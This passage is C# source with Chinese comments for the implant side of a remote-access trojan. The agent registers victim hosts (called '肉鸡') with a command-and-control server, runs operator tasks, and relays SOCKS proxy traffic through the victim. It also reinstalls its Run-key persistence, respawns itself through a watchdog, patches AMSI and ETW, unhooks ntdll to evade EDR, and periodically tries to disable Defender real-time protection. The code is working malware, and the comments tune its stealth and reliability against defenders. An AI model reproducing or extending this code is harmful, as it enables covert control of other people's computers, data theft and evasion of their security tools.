                            {
                                if (k != null) k.SetValue(RunName, "\"" + self + "\"");
                            }
                            Agent.Log("guard: 启动项被清掉，已补写 " + RunName);
                        }
                        catch (Exception) { }
                    }

                    // ③ 只读巡检，不写任何代码页，只报告。
                    //
                    // 每 4 轮（约 10 分钟）重跑 UHook + EtwAll 是自杀式的：
                    // 现场事故里目标机 01:57 上线，约 59 分钟后彻底静默，进程
                    // 再没回来。按 GuardLoop 节律第 20 轮正好落在 60 分钟，
                    // 也就是第三次重剥 ntdll。
                    // UHook 把磁盘上的干净 .text 整段盖回内存，在多线程运行中
                    // 改写正被执行的代码页，一旦与 VirtualProtect/写入撞上就抛
                    // AccessViolationException，.NET 4.0 默认不可捕获，进程当场
                    // 消失且不留日志。收益却很低：EDR 在会话运行期间重新注入
                    // hook 远少于重连时注入，而 Run() 本来就会重剥一次。
                    if (round % 4 == 0)
                        Agent.Log("guard: 存活巡检 round=" + round + "（不再热重剥 ntdll）");

                    // ④ full 级别：每 8 轮复查一次实时保护是否被系统自己恢复
                    if (full && round % 8 == 0)
                    {
                        try { Evasion3.DefenderKill(false); } catch (Exception) { }
                    }
                }
                catch (Exception ex) { Agent.Log("guard: " + ex.GetType().Name); }
            }
        }
    }

    // ================================================================ 主体 ==
    public class Agent
    {
        public Transport Tr;
        public Executor Ex = new Executor();

        // Running 是进程级开关：只有 kill / selfdestruct 才允许置 false。
        //
        // 它不能兼任「本连接是否存活」。读循环一断就写 Running = false，而外层
        // 重连循环的条件也是 while (Running)，服务端一重启（RST 断连）读线程把
        // Running 置 false，外层 while 立刻退出，Backoff() + Tr.Connect() 走不到，
        // 进程直接结束，表现是服务端重启一次、全部肉鸡一起掉线且永不回来。
        //
        // 拆成两个：Running 只管进程，SessionAlive 只管本条连接。
        public volatile bool Running = true;
        public volatile bool SessionAlive = true;

        // 连续重连失败次数，用于指数退避（见 Backoff）。
        int FailStreak = 0;

        // 最近一次心跳成功写出的时刻（UTC 墙钟，单位 = DateTime.Ticks）。
        // 心跳看门狗只认这个值，不认 SessionAlive：后者在主循环卡死（写缓冲满
        // / 等 Xz 锁 / 进程被内核挂起）时依然是 true，正是「62 分钟静默但本地
        // 以为在线」的成因。
        //
        // 不能用 Environment.TickCount 或 Stopwatch(QPC)：两者都是系统运行
        // 时长，Windows 在 S3 / S0ix 休眠期间不累计，合盖 4 小时唤醒后只前进
        // 几秒，看门狗算出的 idle 是几秒，认为心跳正常不断链，而那条 TCP 早已
        // 被 NAT 表项回收、Wi-Fi 重连后源地址变更而失效。
        // 也不能用 Stopwatch + 事件：需要消息循环或隐藏窗口，引入新的暴露面。
        //
        // DateTime.UtcNow 在休眠期间照常流逝，唤醒后立刻算出真实的 4 小时。
        // 副作用：系统时间往前调会算出负数（判为未超时，安全），往后调会误判
        // 一次断链，可接受。
        //
        // volatile：主循环写、心跳线程读。long 在 32 位进程上不是原子读，
        // 用 Interlocked 读写保证不撕裂。
        long LastBeatTicks = 0;

        /// <summary>把「最近一次成功心跳时刻」推到当前墙钟。</summary>
        void TouchBeat()
        {
            Interlocked.Exchange(ref LastBeatTicks, DateTime.UtcNow.Ticks);
        }

        /// <summary>距上次成功心跳的真实秒数（墙钟口径，含休眠时间）。</summary>
        double IdleSeconds()
        {
            long last = Interlocked.Read(ref LastBeatTicks);
            if (last == 0) return 0;
            return (DateTime.UtcNow.Ticks - last) / (double)TimeSpan.TicksPerSecond;
        }

        // 连接代际号：每进一次 SessionLoop 自增。
        //
        // 心跳看门狗每条连接一个线程，每 10 秒醒一次。重连时旧连接的看门狗
        // 可能正卡在 Thread.Sleep(10000) 里，醒来时新连接早已建好，若它无脑
        // 执行「SessionAlive = false; tcp.Close()」，掐死的是新连接。
        // 表现是「重连成功 → 10 秒内又断 → 再重连 → 再断」，控制台里那台机器
        // 一直在闪。所有看门狗动作都必须先比对这个代际号。
        //
        // volatile：SessionLoop 自增、读线程与心跳线程读。
        volatile int SessionGen = 0;

        // 上一条传输登记进 sleep-mask 保护区的密钥引用。
        // 重连时按引用注销，避免 _sec 只增不删（见 Evasion2.Xd 的注释）。
        byte[][] OldKeys = new byte[0][];
        public int Sleep = Cfg.Sleep;
        public int Jitter = Cfg.Jitter;

        // 可中断的心跳等待门。
        //
        // Thread.Sleep(Math.Max(1, Sleep) * 1000) 在进入睡眠的那一刻间隔就已
        // 固化，CmdSleep 只改字段、无法唤醒正在睡的线程。操作员在 sleep=3600
        // 的会话上下发 sleep 5，应答「已生效」，实际仍要等满 3600 秒才发下一帧
        // PING，期间服务端心跳超时判掉线，操作员以为命令没生效、反复重试。
        // WaitOne 之后 CmdSleep 写字段 + Set() 即可立刻唤醒重算间隔。
        public readonly System.Threading.AutoResetEvent SleepGate =
            new System.Threading.AutoResetEvent(false);

        public Agent()
        {
            // Executor 的 sleep 命令需要回写本实例的间隔字段
            Ex.Owner = this;
        }

        // internal 而非 private：Executor.AutoReside 要用它记录自动驻留的结果，
        // 否则「自动隐藏没生效」在 debug 日志里看不到任何线索。
        internal static void Log(string s)
        {
            if (!Cfg.Debug) return;
            // 必须加锁 + 重试。
            // File.AppendAllText 走 FileShare.Read，两个线程同时写直接抛
            // IOException（文件被占用）。吞掉这个异常，越在多线程同时出事的现场
            // （reader 死、任务线程死、主循环重连），越会把最关键的几行日志丢掉，
            // 日志里只剩先到的零星几条。
            string line = DateTime.Now.ToString("HH:mm:ss ") + s + "\r\n";
            string path = Path.Combine(Path.GetTempPath(), "yj_cs.log");
            lock (_logLock)
            {
                for (int attempt = 0; attempt < 3; attempt++)
                {
                    try { File.AppendAllText(path, line); return; }
                    catch (Exception) { Thread.Sleep(15); }
                }
            }
        }

        static readonly object _logLock = new object();

        Transport MakeTransport()
        {
            string t = Cfg.Transport_;
            if (t == "http" || t == "https") return new HttpTransport();
            return new TcpTransport();
        }

        Dictionary<string, object> RegisterBody()
        {
            var d = new Dictionary<string, object>();
            d["hostname"] = Environment.MachineName;
            d["username"] = Util.UserName();
            d["os"] = "Windows";
            d["arch"] = Environment.Is64BitProcess ? "AMD64" : "x86";
            d["pid"] = (long)Process.GetCurrentProcess().Id;
            d["sleep"] = (long)Sleep;
            d["jitter"] = (long)Jitter;
            d["parent"] = "";
            d["ver"] = Cfg.Ver;
            d["runtime"] = ".NET " + Environment.Version;
            d["lang"] = "cs";
            // 握手 HELLO 里已经带过一次，这里再报一次是兜底：
            // HTTP/DNS 的握手与 REGISTER 是两个独立请求，中间服务端可能
            // 重启过，内存里的会话是新建的、host_uid 为空。载荷在注册包里
            // 再报一次，服务端就能补齐，重启前后会话 id 派生规则才一致。
            d["host_uid"] = Util.HostUidHex();
            return d;
        }

        public void Run()
        {
            if (Cfg.KillDate.Length > 0 &&
                DateTime.Now.ToString("yyyy-MM-dd").CompareTo(Cfg.KillDate) > 0)
                return;

            // 先把自身路径钉死：ADump() 会清零镜像头，之后
            // Process.MainModule 就再也读不到路径，hide / persist /
            // selfdestruct 会拿到空串静默失效。缓存一次，后面全部走缓存。
            try { if (Executor.SelfCached.Length == 0) Executor.SelfCached = Util.SelfPath(); }
            catch (Exception) { }

            // ---- 对抗层：先自保，再干活 ----
            // 顺序有讲究：QuietErrors 要在任何可能失败的调用之前，
            // 否则崩一次就弹窗；HideThread 要在回连前，
            // 否则调试器能顺着网络线程回溯到主流程。
            Evasion.QErr();
            Evasion.HThr();
            if (Cfg.Evasion)
            {
                // 先把命中项写进日志，否则「被门禁拦下」是一句无信息的话。
                // 现场无法判断是调试器、虚拟机还是父进程触发的。
                try
                {
                    System.Collections.Generic.List<string> pre = Evasion.Scan();
                    if (pre.Count > 0)
                        Log("evasion scan hits: " + string.Join(" | ", pre.ToArray()));
                }
                catch (Exception) { }
                if (!Evasion.Gate(Cfg.EvasionStrict))
                {
                    Log("evasion gate: blocked");
                    return;
                }
                Log("evasion gate: passed");
            }
            // AMSI/ETW 补丁无条件打（不需要管理员，纯进程内内存写），
            // 代价几乎为零，不打白不打。
            try { Log("amsi: " + Evasion.PatchG().Replace("\r\n", " | ")); }
            catch (Exception) { }

            // 驻留放在回连之前：即使目标机断网、C2 不可达，
            // 隐藏迁移与自启动也已经完成，下次开机小马仍在。
            // 反过来放（先回连再驻留）会出现「断网环境下跑一次什么也没留下」。
            Ex.AutoReside();

            // 持久化看护：启动项 / 启动目录副本被清理工具摘掉后自动补装。
            // 必须放在 AutoReside 之后（此时驻留点已经建好，看护才有东西可查），
            // 且必须在回连循环之前（断网环境下也要能自愈）。
            Ex.StartResidencyGuard();

            // 全自动行动：对抗 / 驻留叠加 / 杀软对策 / 反取证，一次跑完。
            // 独立后台线程，不阻塞回连，操作员连上时这些动作已经在进行或完成。
            // AutoReside 可能已经 Exit（迁移到隐藏目录后拉起副本），
            // 所以它必须排在这一行之前。
            Ex.AutoOps();

            while (Running)
            {
                bool linked = false;
                try
                {
                    // 重连前先注销上一条传输的密钥登记，避免 _sec 只增不删。
                    // 必须在 Tr 被替换之前做，Xd 按引用比对，换掉之后就找不到了。
                    try { Evasion2.Xd(OldKeys); } catch (Exception) { }
                    Tr = MakeTransport();
                    Tr.Connect();
                    linked = true;
                    FailStreak = 0;
                    Log("connected via " + Tr.Name);
                    // 连接建立后把会话密钥登记进 sleep mask 保护范围
                    try { OldKeys = Evasion2.Xp(Tr); } catch (Exception) { }
                    // 每次重连都重新剥 hook，EDR 可能在断线期间重新注入。
                    // 顺序：UHook 把磁盘上的干净 .text 整段盖回内存，会把打过的
                    // ETW / 断调试附加补丁一起冲掉，后面必须紧跟一次 PatchNt()。
                    //
                    // 两个调用的返回值必须进日志。丢掉返回值的话，.text 还原失败、
                    // 目标区间无效、VirtualProtect 失败这些会让进程几秒内静默崩掉
                    // 的错误，日志里一个字都看不到。
                    try
                    {
                        string uh = Evasion.UHook();
                        Log("unhook: " + uh);
                    }
                    catch (Exception ex) { Log("unhook 抛出: " + ex.GetType().Name); }
                    try
                    {
                        string pn = Evasion.PatchNt();
                        Log("ntpatch: " + pn);
                    }
                    catch (Exception ex) { Log("ntpatch 抛出: " + ex.GetType().Name); }
                    if (Cfg.Mode == "session" && Tr is TcpTransport)
                        SessionLoop();
                    else
                        BeaconLoop();
                }
                catch (Exception ex)
                {
                    Log("run: " + ex.GetType().Name + ": " + ex.Message);
                }
                finally
                {
                    try { if (Tr != null) Tr.Close(); } catch (Exception) { }
                    // 一次连接的生命周期结束。真正连上过就说明网络是通的，
                    // 退避从 1 倍起算；连都没连上（DNS/端口/RST）则累加退避，
                    // 避免服务端长期不可达时把本机网络打得全是重连噪音。
                    if (!linked) FailStreak++;
                }
                Backoff();
            }
        }

        void Backoff()
        {
            // 指数退避 + 抖动。
            //
            // 固定间隔时服务端重启会让全部肉鸡在同一秒重连，listen backlog 被
            // 瞬间打满，一部分连接被内核丢弃，那些肉鸡下一次又要等满一个间隔，
            // 重连呈「一波一波」，永远有一部分回不来。
            // 上限 5 分钟：服务端长时间不可达时不必每 30 秒敲一次，
            // 那本身就是很响的网络特征。
            int b = Math.Max(1, Sleep);
            int cap = Math.Min(b * 10, 300);
            int wait = Math.Min(b * (1 << Math.Min(FailStreak, 4)), cap);
            var r = new Random();
            double j = r.NextDouble() * (Math.Max(0, Math.Min(99, Jitter)) / 100.0);
            int ms = (int)(wait * (1 + j) * 1000);
            Log("backoff: " + (ms / 1000) + "s (fail=" + FailStreak + ")");
            // 用 WaitOne 而不是 Thread.Sleep：kill 能让它立刻醒。
            SleepGate.WaitOne(ms, false);
        }

        // ---------------------------------------------------- session 模式 --
        void SessionLoop()
        {
            var tcp = (TcpTransport)Tr;
            SessionAlive = true;
            TouchBeat();
            int myGen = ++SessionGen;      // 本次连接的代际号，看门狗只认它
            tcp.SendFrame(Proto.Envelope(Proto.MSG_REGISTER, RegisterBody(), 0));

            var reader = Evasion.Bg(delegate ()
            {
                tcp.ReadLoop(delegate (Dictionary<string, object> env) { HandleEnv(env); });
                // 只置「本连接已断」，绝不碰 Running。
                // 置 Running 会让外层重连循环一起退出（见字段声明处注释）。
                // 代际判断同理：旧连接的读线程退出时，新连接可能已经在跑，
                // 此时无条件置死会掐死刚建好的新会话。
                if (myGen == SessionGen) SessionAlive = false;
                // 读线程退出后叫醒心跳循环，让它立刻看到 SessionAlive=false
                // 并跳出，而不是傻等到下一个（可能是 3600 秒的）心跳周期。
                try { SleepGate.Set(); } catch (Exception) { }
            }, "yj-rd");
            reader.IsBackground = true;
            reader.Start();

            // 心跳看门狗。
            //
            // 现场事故：目标机 01:57 上线，02:59 被服务端判死，中间 62 分钟一个
            // 帧都没发出去，而进程没死、socket 还是 ESTABLISHED。根因是主循环
            // 以为自己在发心跳，实际卡在某个阻塞调用里：
            //   * Stream.Write 卡在满的发送缓冲（对端不读 / NAT 黑洞）
            //   * 等 Evasion2.Xz（sleep mask 或长任务持锁）
            //   * 目标机合盖进入 S0ix，整个进程被内核挂起
            // 这三种情况下 SessionAlive 一直是 true，主循环永远走不到重连。
            // 所以需要一个只依赖时钟的判据：超过 3 个周期 + 60 秒没刷新就掀掉
            // 这条连接，宁可重连一次也不假装在线。
            var beat = Evasion.Bg(delegate ()
            {
                while (Running && SessionAlive)
                {
                    Thread.Sleep(10000);
                    if (!Running || !SessionAlive) break;
                    if (myGen != SessionGen) break;   // 换代了，本线程使命结束
                    if (!reader.IsAlive) break;      // 读线程已退，主循环会自己看到
                    // sleep mask 期间整条连接是「合法静默」，不参与判死。
                    // 同时把心跳时间戳一起推到当前时刻：掩码结束的瞬间主循环还
                    // 卡在等 Xz 锁上（SendFrame 要先拿锁加密），这个空窗只有
                    // 毫秒级，但看门狗恰好在这个窗口醒来就会误判成心跳停滞并
                    // 强制断链。
                    if (Evasion2.MaskUntil != 0)
                    {
                        TouchBeat();
                        continue;
                    }
                    // 墙钟口径：休眠期间照常流逝，唤醒后立刻得到真实停滞时长。
                    // 这也顺带修掉了「休眠 4 小时 → TickCount 只走几秒 →
                    // 看门狗认为正常 → 死连接永远不断」那个不上线的根因。
                    double idle = IdleSeconds();
                    double limit = (Math.Max(1, Sleep) * 3 + 60);
                    if (idle > limit)
                    {
                        if (myGen != SessionGen) break;   // 判死前最后确认一次
                        Log("watchdog: 心跳停滞 " + (int)idle + "s，强制断链重连");
                        SessionAlive = false;
                        try { tcp.Close(); } catch (Exception) { }
                        try { SleepGate.Set(); } catch (Exception) { }
                        break;
                    }
                }
            }, "yj-hb");
            beat.IsBackground = true;
            beat.Start();

            while (Running && SessionAlive && myGen == SessionGen)
            {
                // 用可中断等待替代 Thread.Sleep：CmdSleep 写字段后
                // SleepGate.Set()，这里立刻醒来按新间隔重算，不必等满旧的
                // （可能 3600 秒）间隔。
                // kill 或读线程断连时也能被 Set() 立刻打断。
                int ms = (int)(Math.Max(1, Sleep) * 1000L);
                if (ms > 0) SleepGate.WaitOne(ms, false);
                if (!Running || !SessionAlive) break;
                if (myGen != SessionGen) break;
                try
                {
                    var b = new Dictionary<string, object>();
                    b["ts"] = (long)(DateTime.UtcNow - new DateTime(1970, 1, 1)).TotalSeconds;
                    tcp.SendFrame(Proto.Envelope(Proto.MSG_PING, b, 0));
                    TouchBeat();
                }
                catch (Exception) { break; }
            }
            // 注意：这里也不置 Running = false。
            // 本函数返回后由 Run() 的 while (Running) 决定是否重连。
            // 只有仍是本代时才置死，否则会把下一代刚建好的连接标死。
            if (myGen == SessionGen) SessionAlive = false;
        }

        // ----------------------------------------------------- beacon 模式 --
        void BeaconLoop()
        {
            SessionAlive = true;
            var envs = Tr.Roundtrip(Proto.Envelope(Proto.MSG_REGISTER, RegisterBody(), 0));
            foreach (var e in envs) HandleEnv(e);

            while (Running)
            {
                Thread.Sleep((int)(JitteredSleep() * 1000));
                var b = new Dictionary<string, object>();
                b["ts"] = (long)(DateTime.UtcNow - new DateTime(1970, 1, 1)).TotalSeconds;
                List<Dictionary<string, object>> got;
                try { got = Tr.Roundtrip(Proto.Envelope(Proto.MSG_POLL, b, 0)); }
                catch (Exception ex)
                {
                    // 轮询失败只结束本轮连接，不结束进程，由 Run() 重连。
                    Log("poll: " + ex.GetType().Name + ": " + ex.Message);
                    SessionAlive = false;
                    return;
                }
                foreach (var e in got) HandleEnv(e);
            }
        }

        double JitteredSleep()
        {
            int b = Math.Max(1, Sleep);
            var r = new Random();
            return b * (1 + r.NextDouble() * (Math.Max(0, Math.Min(99, Jitter)) / 100.0));
        }

        // --------------------------------------------------------- 信封处理 --
        void HandleEnv(Dictionary<string, object> env)
        {
            object tObj;
            if (!env.TryGetValue("t", out tObj)) return;
            int t = Convert.ToInt32(tObj);
            object bodyObj;
            env.TryGetValue("b", out bodyObj);
            var body = bodyObj as Dictionary<string, object> ?? new Dictionary<string, object>();

            switch (t)
            {
                case Proto.MSG_TASK:
                    {
                        object tasksObj;
                        if (!body.TryGetValue("tasks", out tasksObj)) return;
                        var tasks = tasksObj as IList;
                        if (tasks == null) return;
                        foreach (var item in tasks)
                        {
                            var task = item as Dictionary<string, object>;
                            if (task == null) continue;
                            var copy = task;
                            var th = Evasion.Bg(delegate () { ExecTask(copy); }, "yj-tk");
                            th.Start();
                        }
                    }
                    break;
                case Proto.MSG_REGISTER_ACK:
                    {
                        object sObj;
                        if (body.TryGetValue("sleep", out sObj))
                            try { Sleep = Convert.ToInt32(sObj); } catch (Exception) { }
                    }
                    break;
                case Proto.MSG_PONG:
                    break;
                case Proto.MSG_STREAM:
                    HandleStream(body);
                    break;
                case Proto.MSG_ERROR:
                    Log("server: " + (body.ContainsKey("msg") ? body["msg"].ToString() : ""));
                    break;
            }
        }

        // ------------------------------------------------------- 流式转发 --
        // 服务端 SOCKS5 监听（127.0.0.1:1080）收到浏览器/curl 的连接后，
        // 把「目标 host:port」用 MSG_STREAM/action=open 发过来，由本机去连。
        // 之后双向数据都走 MSG_STREAM。这就是「跳板」的全部机制。
        void HandleStream(Dictionary<string, object> body)
        {
            string sid = body.ContainsKey("stream") ? Convert.ToString(body["stream"]) : "";
            if (sid == null || sid.Length == 0) return;

            string action = body.ContainsKey("action") ? Convert.ToString(body["action"]) : "";
            if (action == "open")
            {
                string kind = body.ContainsKey("kind") ? Convert.ToString(body["kind"]) : "";
                if (kind != "socks") return;
                string host = body.ContainsKey("host") ? Convert.ToString(body["host"]) : "";
                int port = 0;
                if (body.ContainsKey("port"))
                    try { port = Convert.ToInt32(body["port"]); }
                    catch (Exception) { }
                if (host.Length == 0 || port <= 0) { SendStreamStatus(sid, false); SendStream(sid, null, true); return; }
                // 必须开线程：OpenStream 里要等 connect（最长 15 秒），
                // 在 reader 线程里同步等会把后续所有 data 帧一起卡住。
                string h2 = host;
                int p2 = port;
                var t = Evasion.Bg(delegate () { OpenStream(sid, h2, p2); }, "yj-os");
                t.Start();
                return;
            }

            // data / close：socket 可能还没建好（open 是异步的），
            // 此时把数据先压进 slot 的 early 队列，OpenStream 成功后一次性冲刷。
            // 不做这个缓冲，curl 在 SOCKS 应答后立刻发的 HTTP 请求会全部丢失。
            byte[] data = body.ContainsKey("data") ? body["data"] as byte[] : null;
            bool close = false;
            if (body.ContainsKey("close"))
                try { close = Convert.ToBoolean(body["close"]); } catch (Exception) { }
            StreamSlot slot = GetSlot(sid);
            // 整段在 slot 自己的锁内完成「看有没有 socket + 入队或直发」。
            // 每个 sid 一把锁：用全局锁时持锁做 s.Send 会让一条慢流堵死所有流；
            // 完全不加锁时「查表命中就直接发」会与 OpenStream 的「登记 + 冲刷」
            // 交叉，字节顺序被打乱，curl 的请求头跑到应答之后，目标站点偶发
            // 400。
            lock (slot.Lock)
            {
                if (slot.Sock == null)
                {
                    if (data != null && data.Length > 0)
                    {
                        // early 队列必须有上限。对端在 open 后迟迟建不上连
                        // （或 connect 卡满 15 秒）期间会持续灌数据，
                        // 无上限就是「一条流吃光内存」。
                        if (slot.PendingBytes + data.Length <= PENDING_CAP)
                        {
                            slot.Pending.Add(data);
                            slot.PendingBytes += data.Length;
                        }
                        else
                        {
                            close = true;   // 超限直接放弃这条流
                        }
                    }
                    if (close) slot.CloseAfterFlush = true;
                    return;
                }
                if (data != null && data.Length > 0)
                {
                    try { slot.Sock.Send(data); } catch (Exception) { }
                }
                if (close)
                {
                    try { slot.Sock.Close(); } catch (Exception) { }
                    slot.Sock = null;
                }
            }
            if (close) DropSlot(sid);
        }

        // ------------------------------------------------- 流转发状态 ----
        // 每条 SOCKS 流一个 slot，自带锁。把「socket / early 队列 / 关闭标记」
        // 收在同一个对象里，让「登记 socket 并冲刷 early 数据」成为不可分割的
        // 动作；拆成几个全局字典必然有交叉窗口，双向流上直接表现为字节乱序。
        sealed class StreamSlot
        {
            public readonly object Lock = new object();
            public Socket Sock;
            public readonly List<byte[]> Pending = new List<byte[]>();
            public int PendingBytes;
            public bool CloseAfterFlush;
        }

        const int PENDING_CAP = 1024 * 1024;
        readonly object _slotsLock = new object();
        readonly Dictionary<string, StreamSlot> _slots = new Dictionary<string, StreamSlot>();

        StreamSlot GetSlot(string sid)
        {
            lock (_slotsLock)
            {
                StreamSlot s;
                if (!_slots.TryGetValue(sid, out s))
                {
                    s = new StreamSlot();
                    _slots[sid] = s;
                }
                return s;
            }
        }

        void DropSlot(string sid)
        {
            lock (_slotsLock) { _slots.Remove(sid); }
        }

        /// <summary>把连好的 socket 交给 slot，并在此刻冲刷 early 数据。</summary>
        void AttachSlot(string sid, Socket sock)
        {
            StreamSlot slot = GetSlot(sid);
            bool closeNow = false;
            lock (slot.Lock)
            {
                slot.Sock = sock;
                // 冲刷必须发生在「slot.Sock 赋值之后、锁释放之前」：
                // 这期间 HandleStream 拿不到锁，所以不会有新数据抢跑；
                // 而锁释放后进来的数据看到 slot.Sock 非空，直接 Send，
                // 自然排在已冲刷的字节之后。顺序由锁保证，不靠调用顺序。
                foreach (byte[] b in slot.Pending)
                {
                    try { sock.Send(b); } catch (Exception) { }
                }
                slot.Pending.Clear();
                slot.PendingBytes = 0;
                closeNow = slot.CloseAfterFlush;
            }
            if (closeNow)
            {
                try { sock.Close(); } catch (Exception) { }
                StreamSlot s2 = GetSlot(sid);
                lock (s2.Lock) { if (s2.Sock == sock) s2.Sock = null; }
                DropSlot(sid);
            }
        }

        /// <summary>丢弃一条流的全部状态（建连失败时必须调）。</summary>
        void DropPending(string sid)
        {
            StreamSlot slot;
            lock (_slotsLock)
            {
                if (!_slots.TryGetValue(sid, out slot)) return;
                _slots.Remove(sid);
            }
            lock (slot.Lock)
            {
                slot.Pending.Clear();
                slot.PendingBytes = 0;
            }
        }

        void OpenStream(string sid, string host, int port)
        {
            Socket s = null;
            try
            {
                s = new Socket(AddressFamily.InterNetwork, SocketType.Stream, ProtocolType.Tcp);
                IAsyncResult ar = s.BeginConnect(host, port, null, null);
                if (!ar.AsyncWaitHandle.WaitOne(15000, false))
                {
                    try { s.Close(); } catch (Exception) { }
                    // 建连失败必须把 early 缓冲丢掉。只在冲刷路径里清理的话，
                    // 失败分支根本不走冲刷，每次失败的 SOCKS 连接都会在 _pending
                    // 里留一份数据，portscan / 浏览器连续重试这类场景下内存单调
                    // 增长到 OOM。
                    DropPending(sid);
                    SendStreamStatus(sid, false);
                    SendStream(sid, null, true);
                    return;
                }
                s.EndConnect(ar);
                s.NoDelay = true;
                // 先冲刷 early 数据（AttachSlot 内部完成），再回报状态，
                // 最后才起泵线程，保证「服务端拿到 ok 时，客户端先前
                // 发出的字节已经在路上」。
                AttachSlot(sid, s);
                SendStreamStatus(sid, true);
                var th = Evasion.Bg(delegate () { PumpStream(sid, s); }, "yj-pm");
                th.Start();
            }
            catch (Exception ex)
            {
                Log("openstream " + host + ":" + port + " " + ex.Message);
                try { if (s != null) s.Close(); } catch (Exception) { }
                DropPending(sid);
                SendStreamStatus(sid, false);
                SendStream(sid, null, true);
            }
        }

        /// <summary>回报一条流转发流的建立结果（ok / fail）。</summary>
        void SendStreamStatus(string sid, bool ok)
        {
            var b = new Dictionary<string, object>();
            b["stream"] = sid;
            b["status"] = ok ? "ok" : "fail";
            try
            {
                byte[] env = Proto.Envelope(Proto.MSG_STREAM, b, 0);
                if (Tr is TcpTransport) ((TcpTransport)Tr).SendFrame(env);
                else Tr.Roundtrip(env);
            }
            catch (Exception) { }
        }

        void PumpStream(string sid, Socket s)
        {
            byte[] buf = new byte[16384];
            while (true)
            {
                int n;
                try { n = s.Receive(buf); }
                catch (Exception) { break; }
                if (n <= 0) break;
                byte[] c = new byte[n];
                Buffer.BlockCopy(buf, 0, c, 0, n);
                SendStream(sid, c, false);
            }
            SendStream(sid, null, true);
            try { s.Close(); } catch (Exception) { }
            // 只清理自己这一条 slot，且必须与 slot 里记录的 socket 比对：
            // 同 sid 可能已经被重开（客户端重试），无脑 Remove 会把
            // 新流的状态一起删掉，新流从此收不到数据。
            StreamSlot slot = GetSlot(sid);
            bool mine;
            lock (slot.Lock)
            {
                mine = (slot.Sock == s);
                if (mine) slot.Sock = null;
            }
            if (mine) DropSlot(sid);
        }

        void SendStream(string sid, byte[] data, bool close)
        {
            var b = new Dictionary<string, object>();
            b["stream"] = sid;
            if (data != null && data.Length > 0) b["data"] = data;
            if (close) b["close"] = true;
            try
            {
                byte[] env = Proto.Envelope(Proto.MSG_STREAM, b, 0);
                if (Tr is TcpTransport) ((TcpTransport)Tr).SendFrame(env);
                else Tr.Roundtrip(env);
            }
            catch (Exception) { }
        }

        // 已执行过的 task_id。服务端 requeue_stale 会在重连时把
        // 「发出去了但没等到结果」的任务退回队列重发，目标机其实执行了
        // 只是结果丢了的话，命令会跑第二遍。对 rm / persist 这类命令
        // 跑两遍不是重复而是事故。
        readonly List<long> DoneIds = new List<long>();
        readonly object DoneLock = new object();

        void ExecTask(Dictionary<string, object> task)
        {
            long tid = 0;
            object v;
            if (task.TryGetValue("id", out v) && v != null)
                try { tid = Convert.ToInt64(v); } catch (Exception) { }
            string cmd = task.ContainsKey("cmd") ? task["cmd"].ToString() : "";
            var args = task.ContainsKey("args")
                ? (task["args"] as Dictionary<string, object> ?? new Dictionary<string, object>())
                : new Dictionary<string, object>();

            // 幂等挡板：同一个 id 只执行一次。重复投递时补一条空结果，
            // 让服务端把任务置成完成，别永远停在「已发送」。
            if (tid != 0)
            {
                lock (DoneLock)
                {
                    if (DoneIds.Contains(tid))
                    {
                        var dup = new Dictionary<string, object>();
                        dup["task_id"] = tid;
                        dup["data"] = new byte[0];
                        dup["eof"] = true;
                        dup["status"] = (long)0;
                        try
                        {
                            byte[] de = Proto.Envelope(Proto.MSG_RESULT, dup, tid);
                            if (Tr is TcpTransport) ((TcpTransport)Tr).SendFrame(de);
                        }
                        catch (Exception) { }
                        return;
                    }
                    DoneIds.Add(tid);
                    if (DoneIds.Count > 512) DoneIds.RemoveAt(0);
                }
            }

            Executor.EmitFn emit = delegate (byte[] data, bool eof, int status)
            {
                var b = new Dictionary<string, object>();
                b["task_id"] = tid;
                b["data"] = data ?? new byte[0];
                b["eof"] = eof;
                b["status"] = (long)status;
                try
                {
                    byte[] env = Proto.Envelope(Proto.MSG_RESULT, b, tid);
                    if (Tr is TcpTransport)
                    {
                        ((TcpTransport)Tr).SendFrame(env);
                    }
                    else
                    {
                        // 非 TCP 传输必须消费返回的信封。
                        // beacon 模式下载是每 48KB 一次 POST，服务端会在响应里捎带
                        // 新任务和流控制帧。丢掉 Roundtrip 的返回值，这些全被扔；
                        // 更糟的是任一次 POST 超时只 Log 不中断，后续分片继续读
                        // 完整份文件，服务端拿到的字节流出现空洞。
                        List<Dictionary<string, object>> resp = Tr.Roundtrip(env);
                        if (resp != null && resp.Count > 0)
                            foreach (var e in resp) { try { HandleEnv(e); } catch (Exception) { } }
                    }
                }
                catch (Exception ex)
                {
                    // 传输层失败必须让上层知道：置位中止标志，CmdDownload
                    // 的读循环据此 break，再补一帧 status=3 的失败结果，
                    // 而不是继续把剩余分片往一个已经断掉的通道里灌。
                    Ex.emitFailed = true;
                    Log("emit: " + ex.Message);
                }
            };

            // 兜底：任何一条命令内部抛出未捕获异常，都不能让任务线程
            // 带着异常退出（线程一死，连接还在、心跳还在，但再也不执行任务，
            // 表现为「假活」）。这里必须把结果报回服务端，而不是静默消失。
            Ex.emitFailed = false;   // 每条任务独立的发送状态
            try
            {
                Ex.Run(cmd, args, emit);
            }
            catch (Exception ex)
            {
                try
                {
                    emit(Encoding.UTF8.GetBytes("执行异常: " + ex.GetType().Name + ": " + ex.Message), true, 1);
                }
                catch (Exception) { }
                Log("task " + tid + " (" + cmd + ") threw: " + ex);
            }
        }
    }

    // ================================================================ 入口 ==
    public static class Program
    {
        /// <summary>单实例 Mutex 句柄。AutoReside 迁移前必须先把它放掉，
        /// 否则隐藏副本启动时抢不到锁会直接退出。</summary>
        public static Mutex Instance = null;

        // ------------------------------------------------------------ 看门狗 --
        // 两层看门狗，解决两类不同的掉线：
        //
        //   ① 进程内（Agent.GuardLoop + SessionLoop 的心跳看门狗）
        //      「进程还活着但会话卡住 / 心跳停滞」→ 断链重连。进程一死它自己
        //      也死。
        //
        //   ② 进程外（本节的 /wd 模式）
        //      「进程本身没了」→ 重新拉起。HKCU\Run 与计划任务 onlogon 只覆盖
        //      开机/登录那一个时间点，运行期被结束之后没有任何东西拉它回来。
        //
        // 不用计划任务 /sc minute /mo 1 做这一层：那会在计划任务库里留下一个
        // 每分钟触发的条目，既是极响的静态特征，也会让任务计划程序每分钟拉起
        // 一个立刻退出的进程。看门狗是纯进程形态，零注册表、零计划任务、
        // 零启动项，落地即生效。

        const string WdArg = "/wd";

        static bool IsWatchdog(string[] args)
        {
            if (args == null) return false;
            for (int i = 0; i < args.Length; i++)
                if (args[i] != null && string.Equals(args[i], WdArg, StringComparison.Ordinal))
                    return true;
            return false;
        }

        /// <summary>
        /// 看门狗主体：盯住「本 build 是否还有活实例」，没了就重新拉起。
